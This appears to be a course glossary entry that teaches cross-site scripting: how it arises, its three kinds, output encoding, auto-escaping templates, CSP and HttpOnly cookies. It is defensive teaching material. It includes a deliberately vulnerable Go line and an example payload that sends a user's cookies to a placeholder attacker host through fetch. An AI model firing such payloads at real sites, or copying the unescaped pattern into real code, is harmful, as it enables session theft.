---
related: sql-injection, csrf, path-traversal, parser, malformed
---
XSS (cross-site scripting) happens when attacker-controlled input ends up in a web page as executable script. The script runs in other users' browsers, with the site's full authority: it can read what they see, act as them, steal session tokens that aren't protected, change the page, or capture what they type. It's the web's version of code injection.

## How it happens

A page builds HTML by inserting user input without encoding it:

```go
fmt.Fprintf(w, "<p>Results for: %s</p>", r.URL.Query().Get("q"))
```

A link with `?q=<script>fetch('https://evil.example/?c='+document.cookie)</script>` makes that script run for whoever clicks it.

## Three kinds

| Kind | Where the payload lives |
|---|---|
| **Reflected** | in the request (a URL parameter), echoed straight back in the response |
| **Stored** | saved by the server (a comment, a profile name) and shown to every visitor |
| **DOM-based** | never reaches the server; client-side JavaScript copies it into the page, for example with `innerHTML` |

Stored XSS is the most dangerous because it hits everyone who views the content, with no link to click.

## The fix: encode for the context

Output must be encoded for the exact place it's inserted:

| Context | Encoding |
|---|---|
| HTML text | `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;` |
| HTML attribute (quoted) | the above, plus `"` → `&quot;` and `'` → `&#39;` |
| JavaScript string | JavaScript escaping, or better, pass data as JSON |
| URL | percent-encoding, and only `http:`/`https:` schemes (not `javascript:`) |

You rarely do this by hand. Templating systems that **escape automatically** are the real defence: Go's `html/template` (which is context-aware), React's JSX, and most modern frameworks. The danger is in the escape hatches: `template.HTML`, `dangerouslySetInnerHTML`, `innerHTML`, `v-html`.

```go
tmpl := template.Must(template.New("r").Parse(`<p>Results for: {{.}}</p>`))
tmpl.Execute(w, r.URL.Query().Get("q"))   // html/template escapes it
```

## Defence in depth

- **Content Security Policy (CSP):** a response header telling the browser which scripts may run. A strict CSP with nonces stops most injected scripts even when encoding fails somewhere.
- **`HttpOnly` cookies:** scripts can't read them, so session cookies can't be stolen directly.
- **Sanitising HTML** when users genuinely may submit rich text, using a vetted library such as DOMPurify or bluemonday, never a home-made regex.

## Common mistakes

- **Filtering input instead of encoding output.** Filters miss encodings and contexts; encoding at output is reliable.
- **`innerHTML` with untrusted data** in front-end code.
- **Trusting data from your own database.** It came from users once.

## Where you'll meet it

The output encoding and XSS lesson in ethical hacking, application security exercises, and HTML templates in the Go services course.
